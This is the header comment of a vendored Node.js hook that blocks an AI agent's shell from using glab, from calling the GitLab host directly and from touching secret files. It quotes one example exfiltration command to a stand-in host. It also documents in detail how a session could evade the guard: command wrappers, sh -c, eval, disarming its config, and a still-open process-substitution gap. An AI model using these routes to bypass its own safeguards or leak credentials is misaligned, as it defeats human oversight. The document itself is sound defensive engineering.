#!/usr/bin/env node
// VENDORED from agent-core@v2.11.0 — do not edit here; open a task in agent-core
/*
 * gitlab-fence — a PreToolUse hook on the Bash tool. It denies, in EVERY
 * session — the interactive session included, not only a dispatched one —
 * three things: a `glab` invocation, a `curl`/`wget` call reaching the
 * project's GitLab host directly, and a command that references a path
 * under the secrets directory. Each refusal names the `mcp__mcp-gitlab-<role>__*`
 * tool to use instead. This is the Task that turns "agents talk to GitLab
 * through the MCP" from a convention into a property (#248's own "Why";
 * this hook is #259).
 *
 * THE THREAT MODEL, STATED PLAINLY (echoed from `docs/mcp-gitlab.md`'s "The
 * fence" section, and from `script-allowlist-guard.cjs`'s own header, which
 * carries the identical statement in full for its own, sibling guard — read
 * either before assuming more coverage than exists): this hook catches
 * confusion and drift, never a session that deliberately works around it,
 * and it cannot — a wrapper script that runs a fenced command in turn is not
 * detectable by heuristics over shell text. The boundary that actually
 * holds is the credential: a script classified for CI or for a human at a
 * terminal fails when run from a session because it has no token, not
 * because this hook refused it (`project_params.md` §9's per-script
 * credential mapping records which).
 *
 * **Deliberately session-type-blind — a decided design point, not an
 * oversight (user decision, 2026-08-23, Task #259).** A `PreToolUse` hook's
 * payload carries no field identifying a sub-session in the first place
 * (measured in `subagent-status-line.cjs`), so an "is this the interactive
 * Architect session" carve-out would have had to INVENT a signal rather
 * than read one that already exists. This hook reads exactly two things off
 * the payload — `tool_input.command` and (indirectly, via
 * `CLAUDE_PROJECT_DIR`/cwd and a `git show HEAD:.mcp.json` call, see "Host
 * discovery" below) `.mcp.json` — and nothing else in the payload is ever
 * inspected, so no extra field (a session id, a cwd, a transcript path, or a
 * field a future Claude Code version might add) can grant an exemption even
 * by accident: there is no code path that would read it.
 *
 * **Carve-out: `git`, and only `git`.** The MCP does not cover git itself
 * (pushing/pulling/branching a real working tree); the credential-agent
 * helper of #264 covers the credential half of that separately, and it does
 * not need a carve-out of its OWN either — it is invoked by `git` internally
 * (a `credential.helper` command) and never names a PAT path on a command
 * line a session composes. **This is now the ONLY exception anywhere in this
 * file — as of the #259 rework (r1), `cp`/`mv` of a role's PAT file into a
 * fresh worktree (`docs/mcp-gitlab.md` "Where the server reads its PAT
 * from") is NO LONGER exempted**: see "Secrets-path matching" below for why,
 * and this file's own commit/MR for the resulting Follow-up (worktree PAT
 * setup needs a git-based or explicitly un-fenced path once this hook is
 * actually wired into a project's own `.claude/settings.json`). Every other
 * apparent need for a carve-out is evidence of a missing MCP tool — the
 * refusal messages below say so and name the tool family to use instead
 * (see `docs/mcp-gitlab.md` for the full inventory), rather than silently
 * widening this hook's own exception list.
 *
 * **This hook's own bypass — the only AGENT-COMPOSED one — is a human
 * running the command by hand, in a genuinely external terminal** — never
 * pasted back into this session with the `!` prefix, which goes through the
 * Bash tool and is denied by this very hook, correctly. It is not the only
 * route past an MCP gap any more: a small, explicitly declared set of
 * `tooling/*.sh`/`tooling/*.cjs` scripts also reaches GitLab directly,
 * gated by `script-allowlist-guard.cjs`'s allowlist and by its own
 * credential boundary, never by this fence. See `docs/mcp-gitlab.md`'s
 * "Escape hatch" section for the full account, including why a server-side
 * `gitlab_raw` passthrough was considered and REJECTED rather than built.
 *
 * This is a Node .cjs script, not a bash hook, for the same reason
 * session-hygiene.cjs / glab-identity.cjs / bash-host-guard.cjs /
 * version-check.cjs are: `node` is already a hard `tooling`-layer
 * precondition (bootstrap.sh checks for it before writing anything), and a
 * bash hook would not run on a Windows consumer.
 *
 * Tokenizer — SHARED with glab-identity.cjs / bash-host-guard.cjs (#204).
 * Loaded from `./shell-tokenize.cjs`, INSIDE a try/catch that fails open:
 * if the module is missing or throws at require time, this hook allows the
 * call rather than crashing — a guard that dies at load time would break
 * every Bash call in a consumer's session, strictly worse than the direct
 * GitLab access it exists to prevent. See that module's own header for the
 * full tokenizer contract (quote-aware, order-sensitive, here-doc-aware).
 *
 * Wrapper resolution — SHARED with commit-message-guard.cjs (#276 rework
 * r1). `commandAndArgs()` / `resolveEnvCommand()` / `skipLeadingFlags()` /
 * `PROCESS_WRAPPER_RESOLVERS` / `resolveCommand()` / `findShellDashC()` used
 * to be defined here inline (#259 rework r2/r3); they now live in
 * `./command-resolve.cjs` (required near the top of this file, alongside
 * `shellTokenize`), extracted once `commit-message-guard.cjs` needed the
 * IDENTICAL resolution and a rework-round Reviewer pass measured it
 * re-deriving that resolution by hand instead — see that module's own
 * header for the full contract and the "why extraction, not a second copy"
 * rationale (including the deliberate contrast against #273's
 * `SECRETS_PATH_RE` duplication). One behavioural gain falls out of the
 * extraction for THIS hook too, not requested on its own account but
 * inherited for free because the resolution is now shared: `resolveCommand()`
 * also strips a bare `(...)` subshell wrapping a whole segment (e.g.
 * `(glab whoami)`), which this hook did not resolve before — see
 * `command-resolve.cjs`'s own header, `stripBareSubshellParens()`, and the
 * `subshell-wrapped-glab-denied` oracle case this rework adds as its
 * regression lock.
 *
 * Matching contract — tokenized, not substring, same discipline as its two
 * siblings (a naive `command.includes('glab')` would fire on a file path or
 * a comment mentioning the word):
 *
 *   1. `tokenize()` + `groupSegments()` (shared module) split the command
 *      string into quote-aware "simple commands" at each `;`/`&&`/`||`/`|`/
 *      `&`/newline boundary, with `'...'`/`"..."` spans, `$(...)`/backtick
 *      substitutions and here-doc bodies all consumed as opaque units — see
 *      the shared module's own header for the full pipeline.
 *   2. Each segment is stripped of any leading `NAME=value` assignment
 *      prefix(es) (`commandAndArgs()` below, same idiom as
 *      `bash-host-guard.cjs`'s own helper), then, if the resulting command
 *      word is `env` (any path prefix / `.exe` suffix stripped first), its
 *      own leading flags (`-i`, `-u NAME`, `--`, ...) and `NAME=value`
 *      arguments are stripped too, in a loop, so `env glab ...`, `env
 *      VAR=x glab ...` and even `env env glab ...` all resolve to the SAME
 *      effective command word `glab` a bare `glab ...` would (`resolveCommand()`
 *      below — #259 rework r1, closing the finding that `env` was a total
 *      bypass, checked empirically: `env glab whoami` and `env
 *      GITLAB_TOKEN=x glab whoami` both allowed before this fix). The
 *      resolved command is then reduced to a basename
 *      (`shellTokenize.commandBasename()`, path prefix and `.exe` suffix
 *      stripped) — matched EXACTLY against `glab`/`curl`/`wget`, never as a
 *      substring of a longer word. A path or comment merely CONTAINING the
 *      word `glab` (e.g. `cat glab-notes.txt`, or a prose line that begins
 *      with it inside a here-doc) is therefore never denied — only the
 *      COMMAND POSITION of a segment is ever compared, arguments are not
 *      scanned for the word `glab` at all.
 *   3. A segment whose resolved command word is `sh`/`bash`/`zsh`/`ksh`/
 *      `dash` AND that carries a `-c`-shaped flag (`-c` itself, or a
 *      combined short-flag cluster containing `c`, e.g. `-lc`/`-ic` —
 *      `findShellDashC()` below) among its LEADING flags (i.e. before any
 *      positional argument, matching real shell option-parsing: once a
 *      positional is seen without `-c` having appeared, that positional is a
 *      script FILE, not a command string, and the accepted "hidden inside a
 *      script file" gap applies instead — see the "known gaps" list below)
 *      has the STRING immediately following that flag re-tokenized and
 *      re-evaluated by this SAME matching pipeline, recursively, up to
 *      `MAX_RECURSION_DEPTH` levels deep — #259 rework r1, closing the
 *      finding that an opaque subshell (`sh -c "glab ..."`, `bash -c "curl
 *      http://<host>/..."`) was a total bypass: the tokenizer already
 *      treated a quoted `-c` argument as one opaque token (correctly, by
 *      design — see shell-tokenize.cjs's own header), but nothing
 *      previously looked INSIDE that token for a second command line. Every
 *      check below (git carve-out, `glab` denial, secrets-path denial,
 *      curl/wget host denial, and this very `-c` recursion again) applies
 *      identically at every recursion level, so `env sh -c "glab ..."` and
 *      `sh -c "env glab ..."` are both caught the same way a bare `glab ...`
 *      is. A segment whose resolved command word is `eval` (#276 rework r2)
 *      is handled the SAME way, with its whole operand list — not a located
 *      flag's value — as the re-tokenized string: `commandResolve.
 *      evalOperandString()` space-joins `eval`'s own args (exactly what the
 *      real builtin does before re-invoking the shell parser on the result),
 *      and the joined string is re-tokenized and re-evaluated by this SAME
 *      pipeline, recursively, under the SAME `MAX_RECURSION_DEPTH` bound —
 *      see `command-resolve.cjs`'s own header, "eval and exec", for why this
 *      is tractable for STATIC operands (`eval glab whoami`) and what it
 *      still cannot see (`eval "$cmd"` — a variable, the same "no variable
 *      expansion" limit this file already accepts everywhere else).
 *   4. A segment whose resolved command word names a known PROCESS-LAUNCHER
 *      WRAPPER — `timeout`, `nice`, `nohup`, `command`, `xargs` or `exec`
 *      (`PROCESS_WRAPPER_RESOLVERS` below, `exec` added #276 rework r2), OR
 *      `find` with an `-exec`/`-execdir`/`-ok`/`-okdir` clause
 *      (`extractFindExecSegments()` below, a structurally different shape —
 *      see "Why an enumeration, and what it does not catch" below for why
 *      these are handled differently and what none of them attempts) — has
 *      its OWN wrapped command resolved and checked by this SAME pipeline,
 *      recursively, exactly as `env` and `sh -c`/`bash -c` already were
 *      before this rework (#259 rework r2, closing the finding that
 *      `timeout 5 glab api projects/3`, and likewise `nohup`, `nice`,
 *      `command`, `xargs` and `find -exec`, all reached `glab` unimpeded —
 *      the wrapper genuinely executed the command, checked empirically by
 *      the Reviewer before this fix). The chain composes: `timeout 5 env
 *      FOO=x nice -n5 glab ...` resolves all the way through, because
 *      `resolveCommand()`'s own loop tries EVERY known unwrap (env, then
 *      each process-wrapper resolver) in sequence until none applies. A
 *      SEPARATE, STRING-shaped case — `eval` — is handled alongside point 3
 *      above, not here: see that point's own module reference
 *      (`command-resolve.cjs`'s header, "eval and exec") for why `eval`'s
 *      wrapped content is a joined operand STRING, not a positional
 *      argument this point's prefix-wrapper shape can express.
 *   5. A `curl`/`wget` segment is denied when either (a) one of its OWN
 *      argument TOKENS (already quote-stripped by the tokenizer, so a token
 *      boundary is a real shell-word boundary, not a raw substring search
 *      over the whole command string) contains the configured GitLab host —
 *      see "Host discovery" below — or (b) the configured host cannot be
 *      determined at all, the fail-CLOSED direction — see "Host discovery,
 *      fail-closed" below.
 *   6. ANY segment (`git` excepted — see the carve-out note above) whose
 *      command word OR whose own argument tokens reference a path under the
 *      secrets directory is denied, REGARDLESS of which binary it is — see
 *      "Secrets-path matching" below. This replaces the closed
 *      `REVEAL_COMMANDS` allowlist the pre-rework version of this file had
 *      (`cat`/`head`/`tail`/`less`/`more`/`type`/`od`/`xxd`/`hexdump`/
 *      `strings`), which was fail-open by construction: any binary NOT on
 *      that list — `awk`, `sed`, `grep`, `tac`, `base64`, `diff`, `python3
 *      -c "print(open(path).read())"`, `node -e "..."`, or `curl -F
 *      file=@<pat-path> http://evil.example.com/upload` (an exfiltration
 *      upload, not a "read" at all, and therefore invisible to a
 *      reader-shaped allowlist even in principle) — read the file
 *      unimpeded. Checked empirically before this rework: every one of the
 *      commands just listed was `allow`. **This point is why the wrapper
 *      class in point 4 was never a secrets-path hole in the first place:**
 *      this check already scans EVERY argument token of a segment, not only
 *      its resolved command word, so `timeout 5 cat .claude/secrets/...`
 *      was already caught before this rework — the missing piece was only
 *      the command-WORD checks (`glab`, `curl`/`wget`) in points 4 and 5,
 *      which look at the resolved command word alone.
 *
 * Host discovery, fail-closed (#259 rework r1; extracted to its own module
 * in #259 rework r3 — see the require block near the top of this file) —
 * reads `.mcp.json` NOT from the working tree (`fs.readFileSync`, the
 * pre-rework behaviour) but from the current branch's own git HEAD (`git
 * show HEAD:.mcp.json`, `readCommittedMcpJson()` in
 * `./gitlab-host-discovery.cjs`), executed with `cwd` set to
 * `CLAUDE_PROJECT_DIR`/`process.cwd()` (git resolves a bare `HEAD:<path>`
 * relative to the repository root regardless of which subdirectory `cwd`
 * is, so this is correct even when the hook runs from a subdirectory of the
 * project). Two independent properties follow:
 *   - **The fence must not be disarmable by the session it fences.**
 *     `.mcp.json` lives in the working tree and this hook is a `PreToolUse`
 *     guard on `Bash` ONLY — it is never consulted for an `Edit`/`Write`
 *     tool call — so the pre-rework version, which read the WORKING-TREE
 *     copy of `.mcp.json`, could be silently disarmed by the very session
 *     being fenced: edit `.mcp.json`'s `MCP_GITLAB_HOST` to a decoy value
 *     with the Edit tool (no denial fires, that tool is not covered), and
 *     every subsequent `curl`/`wget` to the REAL host in the SAME session
 *     stops matching, with no denial and no trace. Reading from git HEAD
 *     instead means an uncommitted edit to the working-tree file has NO
 *     effect on what this hook trusts — checked empirically (see the
 *     oracle's `working-tree-mcp-json-tampering-ignored` case). **The
 *     documented limit:** a session COULD still `git commit` a rewritten
 *     `.mcp.json` and disarm the fence that way — but `git` is the one
 *     carve-out this file already trusts categorically, and a `git commit`
 *     is an auditable action that lands in this repository's own history,
 *     unlike a silent, transient working-tree edit that leaves no trace at
 *     all. This is a real, accepted limit, not a claim of immunity.
 *   - **No configuration failure may result in a permitted call.** A
 *     missing `.mcp.json` (not committed, or `git show` failing for any
 *     other reason — not a git repository, no commits yet, wrong `cwd`),
 *     a malformed one (parse failure, no `mcpServers` object, no usable
 *     `MCP_GITLAB_HOST` value anywhere), or a genuinely AMBIGUOUS one
 *     (two or more `mcpServers.*.env.MCP_GITLAB_HOST` entries naming
 *     DIFFERENT hosts — this project's own convention is one shared host
 *     for every role, `docs/mcp-gitlab.md` "Registration"; seeing more than
 *     one is itself a configuration anomaly, not a case to guess through) —
 *     all three collapse to the SAME "host indeterminate" state
 *     (`discoverGitlabHostResult()` returns `{known: false}`). In that
 *     state EVERY `curl`/`wget` call is denied outright, REGARDLESS of its
 *     target — including a call to a genuinely unrelated host, which would
 *     have been allowed had the host been determinable. This is the
 *     deliberate, stated trade-off: erring toward blocking a legitimate,
 *     unrelated `curl` is the correct failure direction for a guard whose
 *     entire job, on this leg, is telling the GitLab host apart from
 *     everything else — a guard that cannot tell them apart must not guess
 *     "not the GitLab host" merely because its own configuration broke.
 *     (Contrast: the OTHER two legs of this hook — the `glab` denial and
 *     the secrets-path denial — do not depend on `.mcp.json` at all and stay
 *     fully enforced regardless of this leg's state.) Both the
 *     scheme-qualified form (`http://localhost:8929`) and the bare
 *     `host[:port]` form (`curl` accepts either) are matched when the host
 *     IS known.
 *
 * Host-alias coverage (#259 rework r1) — when the single determined host's
 * hostname is one of the three conventional loopback spellings
 * (`localhost`, `127.0.0.1`, `::1`, case-insensitive), the other two are
 * added to the pattern set too, WITH the same port carried over
 * (`expandLoopbackAliases()` in `./gitlab-host-discovery.cjs`) — both the
 * bracketed (`[::1]:8929`) and
 * bare (`::1:8929`) IPv6 forms, since a raw address argument that never went
 * through URL syntax at all (e.g. a plain `ping ::1` argument, however
 * unlikely for `curl`/`wget` specifically) would carry the bare form. A
 * credentialed URL (`http://token:x@localhost:8929/...`) and an explicit
 * port variant need NO separate handling at all: the match is already a
 * SUBSTRING test on a whole argument token (`argMatchesHost()`), so a
 * pattern like `localhost:8929` matches equally whether or not the token
 * carries userinfo before the host or extra path after it — checked by the
 * oracle's own `credentialed-url-still-denied` case, which is a regression
 * lock, not new matching logic. **Documented, honest limit — this is an
 * alias LIST, not a proof of completeness:** a custom `/etc/hosts`/`hosts`
 * file entry pointing some OTHER name at the same loopback address, an
 * IPv4-mapped IPv6 literal (`::ffff:127.0.0.1`), a reverse proxy or SSH
 * port-forward exposing the same GitLab instance under a genuinely
 * different host or port, or a Docker container's internal hostname
 * resolving to the same instance from inside a job container (see
 * `project_params.md` §9's own `PRIVATE_API_V4_URL_OVERRIDE` — a real
 * example of exactly this from this repository's own CI) are ALL invisible
 * to this hook. It knows three spellings of "this machine, this port" and
 * nothing about network topology beyond that.
 *
 * Secrets-path matching (#259 rework r1 — widened from a closed reader
 * allowlist to a class-based check, see point 5 above) — `.claude/secrets`
 * anywhere in an argument token OR the command token itself (either slash
 * direction, case-insensitive — a Windows path and a POSIX one alike),
 * matching the default `MCP_GITLAB_SECRETS_DIR` every consumer of
 * `tooling/mcp-gitlab/` already uses (`gitlab.cjs`'s own
 * `DEFAULT_SECRETS_DIR`) — not `.pat` specifically, so a differently named
 * credential file dropped in the same directory is covered too. This now
 * fires for ANY command referencing such a path (the `git` carve-out
 * excepted), not only a "reading" command — the property wanted is "no
 * command may reference a path under the secrets directory at all,
 * whatever the binary", because a closed list of "reading" verbs is
 * fail-open by construction (see point 5 above) and a reveal is not
 * limited to a command whose PURPOSE is reading (an upload/exfiltration
 * command references the same path just as visibly). **This is a real
 * behavioural narrowing, not merely a bugfix: `cp`/`mv` of a role's PAT
 * file into a fresh worktree — previously an explicit, documented exception
 * (`docs/mcp-gitlab.md` "Where the server reads its PAT from") — is now ALSO
 * denied once this hook is wired**, since `git` is the only carve-out this
 * file recognizes anywhere. That is a genuine operational conflict with the
 * currently documented worktree-preparation step, left as a Follow-up for
 * the Architect rather than resolved here (out of this rework's scope): see
 * this Task's own commit/MR for the pointer.
 *
 * Secrets-path matching, RAW-TEXT leg (#278) — the check above runs against
 * the TOKENIZED, escape-processed argument (`shellTokenize.tokenize()`'s
 * `value`), which is exactly right for every case where POSIX escape rules
 * still leave the secrets-path substring intact — but a double-quoted
 * Windows path used to lose its own `\` separators entirely (fixed in
 * `shell-tokenize.cjs` itself, same Task), and an UNQUOTED one loses them
 * for a reason that is NOT a bug and cannot be "fixed" in the tokenizer at
 * all: outside quotes, POSIX has a real shell consume every unescaped `\`
 * exactly the same way (verified empirically against real Git-Bash on this
 * repository's own platform — see `shell-tokenize.cjs`'s own header,
 * "Backslash-escape rules" — outside-quotes leg), so a naive `cat
 * C:\dev\...\secrets\...pat` typed with single backslashes never reaches the
 * real file either, in the ACTUAL shell OR in this hook's tokenized view of
 * it — changing that would make the tokenizer WRONG about real shell syntax
 * everywhere else it is used, to chase a form that was never independently
 * exploitable in the first place. This second leg exists anyway, as
 * belt-and-suspenders, checking each segment's RAW, pre-escape-processing
 * source text (`shellTokenize.groupSegments(tokens, 'raw')` — see that
 * function's own header) against the SAME `SECRETS_PATH_RE`, for every
 * segment not already exempted by the `git` carve-out. Because it runs on
 * text that never had ANY escape processing applied, it denies a command
 * whose ORIGINAL, as-typed source unambiguously names a secrets path
 * regardless of which of the four forms Task #278 catalogued was used to
 * write it (double-quoted, unquoted, the `\\?\` extended-length prefix, or
 * mixed `/`/`\` separators) — all four contain the literal, un-escaped
 * substring `.claude\secrets` or `.claude/secrets` in their own RAW text,
 * by construction, before any quote or backslash of theirs is interpreted
 * at all. **Scope, stated plainly: this leg runs at the TOP-LEVEL segments
 * of `evaluateCommandString()` (which also covers every `sh -c`/`bash -c`
 * recursion, since that recursion re-enters this same function on the inner
 * string) but NOT inside a `find -exec` clause** (`extractFindExecSegments()`
 * calls `checkSegment()` directly on an already-narrowed `args` slice with
 * no raw counterpart threaded through it) — a secrets path hidden behind
 * BOTH an escape-defeating quoting trick AND a `find -exec` wrapper is a
 * narrower, compound gap this rework does not close, named rather than
 * implied away, consistent with this file's own "Why an enumeration"
 * discipline elsewhere. The ordinary (non-`-exec`) per-token check above
 * still applies to a `find -exec` clause's own arguments exactly as before.
 *

 * Why an enumeration, and what it does not catch (#259 rework r2) — this is
 * the THIRD time an enumeration in this hook has proved fail-open (the
 * original closed `REVEAL_COMMANDS` allowlist, then the `env`-only unwrap,
 * now the wrapper set this rework closes). Before extending the list again,
 * the alternative actually considered was a fully structural rule: instead
 * of naming wrappers, decide from the TOKEN SET of a segment rather than its
 * command POSITION — e.g. deny a segment that contains the literal token
 * `glab` ANYWHERE, not only at the command word. That rule was rejected: it
 * would flag a segment that merely PRINTS the word (`echo glab`, `printf
 * '%s' glab`) exactly the way it would flag one that RUNS it, widening the
 * denial side in a way the existing `path-arg-mentioning-glab-not-denied` /
 * `comment-mentioning-glab-not-denied` oracle cases (point 2 above) exist
 * specifically to keep narrow — over-refusal is a real, stated cost here,
 * not a safe default to fall back on. No OTHER structural rule was found
 * that resolves a wrapper's wrapped-command position without knowing that
 * wrapper's own flag shape: `nice -n 10 glab ...` and `timeout 5 glab ...`
 * both put a VALUE (not the wrapped command) directly after a flag, so a
 * position-only rule ("skip `-`-prefixed tokens, the next bare word is the
 * command") resolves `10`/`5` as the command instead of `glab` — silently
 * wrong, not merely incomplete. **The enumeration below is therefore a
 * deliberate, stated choice, not a fourth silently-incomplete list — as of
 * #276 rework r1 it lives in `./command-resolve.cjs`, SHARED with
 * `commit-message-guard.cjs` (see this file's own header, "Wrapper
 * resolution"), not inline in this file any more; the account below is
 * unchanged in substance, only in WHERE the table itself now lives:**
 *   - `PROCESS_WRAPPER_RESOLVERS` covers exactly the six wrapper binaries
 *     the Reviewer verified live (`timeout`, `nice`, `nohup`, `command`,
 *     `xargs`, and — #276 rework r2 — `exec`) via one SHARED algorithm
 *     (`skipLeadingFlags()`, a generalization of the `env`-unwrap idiom that
 *     already existed), not six independent bespoke checks — the
 *     enumeration is the TABLE of names and their value-taking flags, not
 *     the logic that walks past them.
 *   - `eval` (#276 rework r2) is handled separately again, one level up (see
 *     point 3 in the "Matching contract" list above) — its wrapped content
 *     is not a positional token in its own argv at all, it is the ENTIRE
 *     argv, space-joined into a new string and re-parsed, the same
 *     STRING-shaped wrapping `sh -c` already has (see
 *     `command-resolve.cjs`'s own header, "eval and exec", for the full
 *     account of why this is tractable for static operands and what it is
 *     not — a variable argument, same as everywhere else in this file).
 *   - `find -exec`/`-execdir`/`-ok`/`-okdir` is handled separately
 *     (`extractFindExecSegments()`) because its wrapped command is not a
 *     leading token at all — it starts mid-expression, right after the
 *     flag, and runs to a literal `;` or `+` terminator, a shape no
 *     prefix-wrapper resolver can express.
 *   - **What this still does NOT catch, named rather than implied away:**
 *     any OTHER process launcher — `setsid`, `ionice`, `chrt`, `flock`,
 *     `stdbuf`, `su -c`, `sudo`, `doas`, `script -c`, `unbuffer`, GNU
 *     `parallel`, a `watch` invocation, and any wrapper this project has not
 *     yet been shown a live bypass through — passes through unresolved,
 *     exactly like an unlisted binary always has in this hook. `xargs`'s own
 *     flag table lists the common value-taking short flags
 *     (`-I`/`-L`/`-n`/`-P`/`-s`/`-a`/`-d`/`-E`) but not every GNU extension
 *     (`-i[replace-str]`/`-l[max-lines]`/`-e[eof-str]` are treated as
 *     boolean, since their optional argument — when present at all — is
 *     ATTACHED to the flag token itself, e.g. `-ifoo`, never a separate
 *     token, so treating them as value-consuming would incorrectly eat the
 *     real wrapped-command token instead). `timeout`'s own mandatory
 *     DURATION positional (the token between its flags and its wrapped
 *     command, e.g. the `5` in `timeout 5 glab ...`) is skipped
 *     unconditionally, once, after its flags. **Correction (#259 rework
 *     r3): an old-style BSD `nice -10 glab ...` (adjustment glued to the
 *     flag with no `=`/space) was previously listed here as an accepted
 *     gap — that was wrong. `nice`'s resolver calls the SAME
 *     `skipLeadingFlags()` every other entry in this table uses, which
 *     skips ANY `-`-prefixed leading token as a boolean flag, `-10`
 *     included, whether or not it is one of `nice`'s own named
 *     `valueFlags`; `glab` is still the very next token, so it resolves
 *     and is denied exactly like every other `nice`-wrapped case
 *     (regression-locked as `nice-old-style-glued-flag-glab-denied` in
 *     `tests/hook-tokenizers.test.sh`). This is not a hole in `nice`
 *     specifically — it is a byproduct of `skipLeadingFlags()` treating
 *     every leading `-token` as boolean unless it is a NAMED value flag,
 *     which is generous in the safe (denying) direction here but is the
 *     same reason `xargs`'s unlisted GNU extensions above are called out
 *     as a gap only where they'd eat the wrapped-command token, not
 *     merely because they are unlisted.** None of this is a hole `glab`
 *     itself can use to route around a RESOLVED wrapper, though: once a
 *     wrapper resolves to `glab` at all, the denial is unconditional,
 *     exactly as point 4 above says.
 *
 * Substitution recursion (#316) — CLOSED, no longer an accepted gap: every
 * `$(...)`/backtick body `shell-tokenize.cjs` surfaces (see that module's
 * own header) is re-evaluated by `evaluateCommandString()` itself,
 * recursively, through the SAME pipeline as everything else on this list —
 * so `echo "$(cat .claude/secrets/gitlab/coder.pat)"` (this hook's own
 * former textbook example of the gap) is now denied exactly like a bare
 * `cat .claude/secrets/gitlab/coder.pat` is, and `X="$(glab api projects/3)"`
 * is denied exactly like a bare `glab api projects/3` is. `git` stays
 * carved out INSIDE a substitution too (`checkSegment()`'s own carve-out
 * applies at every recursion level identically), so `X="$(git rev-parse
 * HEAD)"` stays allowed. Bounded by the same `MAX_RECURSION_DEPTH` as the
 * `-c`/`eval` recursion below, composing with it rather than duplicating it:
 * a substitution inside a DOUBLE-quoted `-c`/`eval` string is caught without
 * needing the `-c`/`eval` unwrap at all (real POSIX still expands `$(...)`
 * inside double quotes, so the outer shell — this hook's own top-level
 * scan — already sees it); a substitution inside a SINGLE-quoted one is
 * caught only once the `-c`/`eval` recursion re-tokenizes that string fresh,
 * at which point the substitution is no longer inside any quote from that
 * fresh parse's own perspective. See `shell-tokenize.cjs`'s own header for
 * the here-doc-body decision and the nested-quote-inside-substitution fix
 * this same Task made to the tokenizer itself.
 *
 * Here-doc body recursion (#388) — CLOSED, no longer an accepted gap: this
 * hook used to recurse into a `sh -c`/`bash -c` inner string, an `eval`
 * operand string, and a `$(...)`/backtick substitution body, but NOT into a
 * here-doc body fed to a shell's own stdin (`sh <<'EOF' ... EOF`, `bash
 * <<EOF ... EOF` — no `-c` anywhere, so the `-c` recursion above never saw
 * it) — a full, untested bypass of every leg this hook checks, exactly the
 * class #381 found and fixed in `git-bans-guard.cjs` first (that hook's own
 * header, "COVERAGE, STATED EXACTLY", is the fuller account; this hook's fix
 * is modeled on it directly, reusing the SAME shared accessor rather than a
 * private copy). `evaluateCommandString()` now also recurses into every
 * `{delim, quoted, body}` record `shellTokenize.collectHeredocs()` surfaces
 * at its own level — quoted or unquoted delimiter alike, since the body TEXT
 * itself (as opposed to a substitution found INSIDE it, already covered
 * above) is what a shell reads as its script regardless of whether the
 * delimiter suppressed expansion — through the SAME pipeline as every other
 * recursion here, bounded by the SAME `MAX_RECURSION_DEPTH`, combined with
 * the substitution recursion under ONE bound check (mirroring
 * `git-bans-guard.cjs`'s own `evaluateCommandString()` exactly): fail CLOSED
 * at the bound, never silently allowed, exactly like every other recursion
 * in this file. So `sh <<'EOF'\nglab api projects/3\nEOF` and `bash
 * <<EOF\ncat .claude/secrets/gitlab/coder.pat\nEOF` are now denied exactly
 * like their bare, unwrapped forms are; an ordinary here-doc whose body is
 * plain prose stays allowed, same as before.
 *
 * Process substitution `<(...)`/`>(...)` — a DECIDED, NAMED accepted gap
 * (#388), not silence: `shell-tokenize.cjs` has no concept of this
 * construct at all — a bare `<` not followed by a second `<` (see the
 * here-doc-start check above) falls through to `appendToWord()` one
 * character at a time, so `diff <(glab api projects/3) /dev/null` tokenizes
 * as ordinary words (`<(glab`, `api`, `projects/3)`, ...), never as a
 * command word `glab` in COMMAND POSITION of any segment this hook
 * evaluates — the hidden `glab`/`curl`/secrets-path reference passes
 * unchecked. Covering it properly needs the SAME shape of work
 * `$(...)`/backtick substitution surfacing got at #316: recognizing
 * `<(`/`>(` as an opaque, paren-balanced span in the SHARED tokenizer and
 * surfacing its inner body for recursive re-evaluation — not a private,
 * hand-rolled scan inside this one hook, which would be exactly the
 * "hand-derived second copy" defect class this file's own header already
 * rejects for the wrapper table above ("Why an enumeration, and what it does
 * not catch"). That tokenizer change ripples into every OTHER consumer of
 * `shell-tokenize.cjs`'s substitution surfacing too (`glab-identity.cjs`,
 * `bash-host-guard.cjs`, `commit-message-guard.cjs`, `git-bans-guard.cjs`,
 * `commit-identity-guard.cjs`, `worktree-isolation-guard.cjs`) — a change of
 * that shape and blast radius is this Task's own explicitly out-of-scope
 * territory ("Do not change what the fence forbids — only where it looks",
 * the same discipline #328 already applies to unifying `tests/*.test.sh`
 * wiring in an unrelated Task), not something to fold in unreviewed
 * alongside the here-doc fix above. Recorded here as a genuine, live gap —
 * regression-locked in this hook's own oracle
 * (`process-substitution-glab-not-denied-accepted-gap` in
 * `tests/hook-tokenizers.test.sh`) so this claim cannot silently go stale —
 * and named as a Follow-up for a dedicated Task, not left implied or
 * silently "probably fine".
 *
 * Deliberately still a heuristic, not a shell parser, and the following are
 * known, accepted gaps rather than oversights: no variable expansion (`curl
 * $GITLAB_HOST/...` is invisible to the host check), no alias/function
 * resolution, a `glab`/`curl`/`cat` call hidden inside a script this hook
 * cannot see (`bash foo.sh`, i.e. a shell invocation WITHOUT `-c`, and
 * without the stdin-here-doc shape #388 now covers) is invisible to it, and
 * process substitution `<(...)`/`>(...)` (#388, see above) — a `$(...)`/
 * backtick command substitution or a here-doc body fed to a shell's own
 * stdin are NO LONGER on this list, see "Substitution recursion" (#316) and
 * "Here-doc body recursion" (#388) above. `env`'s more exotic
 * flags (`-S`,
 * which itself re-splits a single string argument into a new argv — GNU
 * coreutils only) are not specially parsed; `resolveCommand()` treats any
 * unrecognized `env` flag as a bare flag to skip past, which is safe for the
 * common cases (`-i`, `-0`, `-v`, ...) but not a claim of exhaustive `env`
 * option coverage. The `sh -c`/`bash -c` recursion (and, as of #316, the
 * substitution recursion, and the `find -exec` recursion, alongside it) is
 * bounded at `MAX_RECURSION_DEPTH` levels — a pathologically self-nesting
 * string beyond that depth is FAIL CLOSED, not open: content
 * still left uninspected at the bound denies with
 * `commandResolve.RECURSION_BOUND_DENY_MESSAGE`, it is never silently
 * treated as allowed (see command-resolve.cjs's own header, "Recursion
 * bound — fail CLOSED, not open", for the full decision and reason — this
 * replaces the prior "fail-open ONLY at that one, deliberately generous
 * bound" posture this paragraph used to describe). None of this is a hole a `glab` invocation can use
 * to route around the fence, though: `glab` itself is ALWAYS denied
 * outright, at the command-word position (after `env`/`-c` resolution),
 * regardless of what token(s) follow it — there is no argument shape that
 * satisfies it.
 *
 * Module load failure — fail CLOSED (#276 rework r2; the THIRD deliberately
 * fail-CLOSED leg alongside host discovery and secrets-path matching below).
 * A rework-round Reviewer pass measured, live, that deleting or corrupting
 * `tooling/hooks/command-resolve.cjs` did not merely disable the wrapper
 * cases this hook resolves through it — it disabled EVERY check this hook
 * makes, silently: `glab ...`, `cat .claude/secrets/...` and a plain `git
 * commit -m "Fixes #123"` all reached `allow`, because `main()`'s own
